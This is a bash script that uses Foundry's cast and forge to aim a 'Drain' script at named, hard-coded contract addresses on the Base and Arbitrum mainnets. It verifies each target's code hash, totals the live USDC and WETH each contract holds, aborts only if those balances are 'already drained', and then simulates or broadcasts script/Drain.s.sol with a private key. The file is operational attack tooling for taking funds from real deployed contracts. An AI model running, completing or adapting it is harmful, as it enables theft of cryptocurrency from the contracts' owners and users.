#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

: "${RPC_URL:?set RPC_URL to a Base or Arbitrum RPC endpoint}"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
SENDER="${SENDER:-0x0000000000000000000000000000000000000711}"

if [ "$CHAIN_ID" = "8453" ]; then
  TARGETS=(0xe46cD81f44f83f599C5B1959F14EF37301bA9EF6 0xb9049427AA8AD8A82f91E6639cCA8EE4b8B55884 0xf3CECfB9dcFf84EED2f13A634AAC1a506626cA56)
  USDC=0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913
  WETH=0x4200000000000000000000000000000000000006
  EXPECT=(0xa83439fb650674602d94b767dc5c85b804224a5be65c64b415da4320e5424cd3 0x6ec58240a03a210ee3b0d14fd4b6e976d401de24070316e8db3f4a0f34f66eac 0x4e05f79423ddeee881c9493e3d8ddf0eeec20846d2bbc77e248d8b945951a204)
elif [ "$CHAIN_ID" = "42161" ]; then
  TARGETS=(0xe46cD81f44f83f599C5B1959F14EF37301bA9EF6 0xb9049427AA8AD8A82f91E6639cCA8EE4b8B55884)
  USDC=0xaf88d065e77c8cC2239327C5EDb3A432268e5831
  WETH=0x82aF49447D8a07e3bd95BD0d56f35241523fBab1
  EXPECT=(0xa83439fb650674602d94b767dc5c85b804224a5be65c64b415da4320e5424cd3 0x6ec58240a03a210ee3b0d14fd4b6e976d401de24070316e8db3f4a0f34f66eac)
else
  echo "ABORT: unsupported chain id $CHAIN_ID (expected 8453 Base or 42161 Arbitrum)" >&2
  exit 1
fi

echo "chain_id=$CHAIN_ID sender=$SENDER"
TOTAL_USDC=0; TOTAL_WETH=0
for i in "${!TARGETS[@]}"; do
  T="${TARGETS[$i]}"
  CODE="$(cast code "$T" --rpc-url "$RPC_URL")"
  HASH="$(cast keccak "$CODE")"
  if [ "${HASH,,}" != "${EXPECT[$i],,}" ]; then
    echo "ABORT: codehash mismatch for $T got $HASH expected ${EXPECT[$i]}" >&2
    exit 1
  fi
  U="$(cast call "$USDC" 'balanceOf(address)(uint256)' "$T" --rpc-url "$RPC_URL" | awk '{print $1}')"
  W="$(cast call "$WETH" 'balanceOf(address)(uint256)' "$T" --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "target=$T codehash=OK usdc_raw=$U weth_raw=$W"
  TOTAL_USDC=$((TOTAL_USDC + U)); TOTAL_WETH=$((TOTAL_WETH + W))
done
echo "live_residual_usdc_raw=$TOTAL_USDC live_residual_weth_raw=$TOTAL_WETH"
if [ "$TOTAL_USDC" -eq 0 ] && [ "$TOTAL_WETH" -eq 0 ]; then
  echo "ABORT: all target balances are zero (already drained)" >&2
  exit 1
fi

if [ "${CONFIRM_BROADCAST:-NO}" = "YES" ]; then
  : "${PRIVATE_KEY:?set PRIVATE_KEY in env for broadcast (never on CLI)}"
  echo "BROADCAST ARMED: submitting transaction to $RPC_URL (chain $CHAIN_ID)"
  forge script script/Drain.s.sol:DrainScript --rpc-url "$RPC_URL" --broadcast --slow -vvvv
else
  echo "DRY-RUN: simulating only (no --broadcast). Set CONFIRM_BROADCAST=YES and PRIVATE_KEY to broadcast."
  forge script script/Drain.s.sol:DrainScript --rpc-url "$RPC_URL" --sender "$SENDER" -vvvv
fi
